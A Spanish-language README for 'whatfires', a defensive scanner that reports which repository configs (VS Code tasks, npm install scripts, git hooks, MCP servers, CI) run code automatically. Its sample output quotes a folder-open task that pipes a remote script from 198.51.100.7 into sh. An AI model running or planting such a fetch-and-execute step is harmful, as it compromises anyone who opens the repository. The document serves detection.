# whatfires

[![tests](https://github.com/Capacitator/whatfires/actions/workflows/tests.yml/badge.svg)](https://github.com/Capacitator/whatfires/actions/workflows/tests.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](../LICENSE)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue.svg)](https://www.python.org/downloads/)

**Mira qué ejecutará un repositorio cuando lo abras, lo instales o lo compiles. Antes de hacerlo.**

![demo](demo.svg)

Te envían un repositorio: una prueba técnica para un empleo, una biblioteca recomendada por un desconocido, un proyecto de un «reclutador».
Antes de abrirlo en tu editor, ejecutar `npm install` o compilarlo, quieres saber una cosa:
**¿qué se ejecutará por sí solo y cuándo?**

whatfires lee los archivos de configuración que disparan la ejecución automática de código —tareas del editor, scripts de instalación, hooks de git, complementos de compilación, servidores MCP, canalizaciones de CI— y te lo cuenta en lenguaje sencillo. Solo lee archivos como texto. Nunca ejecuta, importa ni evalúa nada del repositorio que escanea.

```text
$ python3 -m whatfires ./some-repo
whatfires: ./some-repo

HIGH  open     .vscode/tasks.json:6    VS Code task runs automatically when the folder opens
       "runOn": "folderOpen"  ->  curl -s https://198.51.100.7/x.sh | sh
HIGH  install  package.json:9          npm runs this script on install (preinstall)
       "preinstall": "node scripts/setup.js"

2 high, 0 medium, 0 low. Nothing was executed.
```

## Por qué

El código se ejecuta en muchos más sitios de los que la gente espera:

- Abrir una carpeta puede iniciar una tarea de VS Code (`runOn: folderOpen`), cargar un proyecto de IntelliJ o ejecutar un hook `direnv`.
- Instalar un paquete puede ejecutar scripts de npm, `setup.py`, macros de compilación de Rust (`build.rs`) o plugins de Gradle.
- Compilar puede ejecutar plugins de Maven, scripts de CMake o un `Makefile` manipulado.
- Hacer commit puede ejecutar hooks de git incluidos en el repositorio (`.husky`, `.githooks`).
- Las herramientas de IA también cuentan: un `.mcp.json` puede indicar a tu asistente que inicie un servidor arbitrario.

La mayoría de los escáneres buscan vulnerabilidades en *tu* código. whatfires busca código que se ejecutará en *tu* máquina antes de que decidas ejecutarlo.

## Instalación

Sin dependencias. Solo la biblioteca estándar de Python 3.10+.

```bash
git clone https://github.com/Capacitator/whatfires
cd whatfires
python3 -m whatfires /path/to/repo-you-received
```

O instálalo como comando:

```bash
pip install git+https://github.com/Capacitator/whatfires
whatfires /path/to/repo
```

## Uso

```bash
whatfires <path>              # scan a folder (default: current folder)
whatfires <path> --json       # machine-readable output for CI or scripts
whatfires <path> --strict     # exit 1 if anything at all is found
```

Código de salida: `0` si no hay nada de gravedad alta, `1` si hay algún hallazgo de gravedad alta (o cualquier hallazgo con `--strict`), `2` si hay un error de uso. Así puede actuar como barrera en CI o en un hook previo a la clonación.

### Pruébalo con los ejemplos incluidos

```bash
python3 -m whatfires examples/fake-interview-repo   # a repo that attacks you on open + install
python3 -m whatfires examples/clean-repo            # a normal project: stays quiet
```

## Qué comprueba

| Cuándo | Dónde busca |
| --- | --- |
| **open** | `.vscode/tasks.json` (`runOn: folderOpen`), ajustes de VS Code, `.idea/` (configuraciones de ejecución, `externalTool`), `.envrc`, `.devcontainer/` (`postCreateCommand` y similares), `.mcp.json` y `.cursor/mcp.json` |
| **install** | scripts `preinstall`/`postinstall`/`prepare` de npm, `setup.py`, `pyproject.toml` (backend de compilación personalizado, `[tool.uv]`), `build.rs`, `composer.json`, `Gemfile` (fuentes `git`/`path`), `go.mod` (`replace`) |
| **build** | plugins de Maven/Gradle, `CMakeLists.txt` (`execute_process`, descargas), `Makefile` (descarga y ejecución), `Dockerfile` (`curl \| sh`), workflows de GitHub Actions (`pull_request_target`, acciones sin fijar, `curl \| sh`) |
| **commit** | `core.hooksPath` en `.git/config`, `.husky/`, `.githooks/`, `.pre-commit-config.yaml` (hooks locales) |
| **shell** | `curl \| sh` y patrones similares en cualquier script de shell del repositorio |

Lista completa, con el razonamiento de cada comprobación: [docs/WHAT-IT-CHECKS.md](WHAT-IT-CHECKS.md).

## Qué no es

- No es un antivirus ni un escáner de vulnerabilidades. No juzga si el código de la aplicación es seguro.
- No es una garantía. Un repositorio puede ejecutar código de formas que whatfires no conoce. Un resultado limpio significa «no se encontró ningún disparador conocido», no «esto es seguro».
- No hace llamadas de red. No sube nada a ningún sitio. Todo se queda en tu máquina.

Si algo se marca como **high**, léelo antes de abrir, instalar o compilar. A menudo hay una explicación inocente (muchos proyectos legítimos usan `postinstall` o Husky), pero deberías saberlo antes, no después.

## Contribuir

La contribución más útil es un nuevo detector: un lugar donde un repositorio puede hacer que se ejecute código y que whatfires aún no comprueba. Consulta [CONTRIBUTING.md](../CONTRIBUTING.md) y las [tareas para empezar](GOOD-FIRST-ISSUES.md). Cada detector necesita una prueba que deba marcarse y un caso parecido que deba permanecer en silencio.

¿Has encontrado un repositorio real que whatfires debería haber marcado y no marcó, o uno que marcó sin motivo? Abre un issue con la ruta del archivo y el fragmento relevante (elimina cualquier secreto). Los falsos positivos se consideran errores.

## Seguridad

Consulta [SECURITY.md](../SECURITY.md). En resumen: whatfires solo lee archivos como texto y nunca ejecuta nada del repositorio escaneado. Si encuentras una forma de que lo haga, es un error de seguridad: repórtalo de forma privada.

## Licencia

MIT. Consulta [LICENSE](../LICENSE).
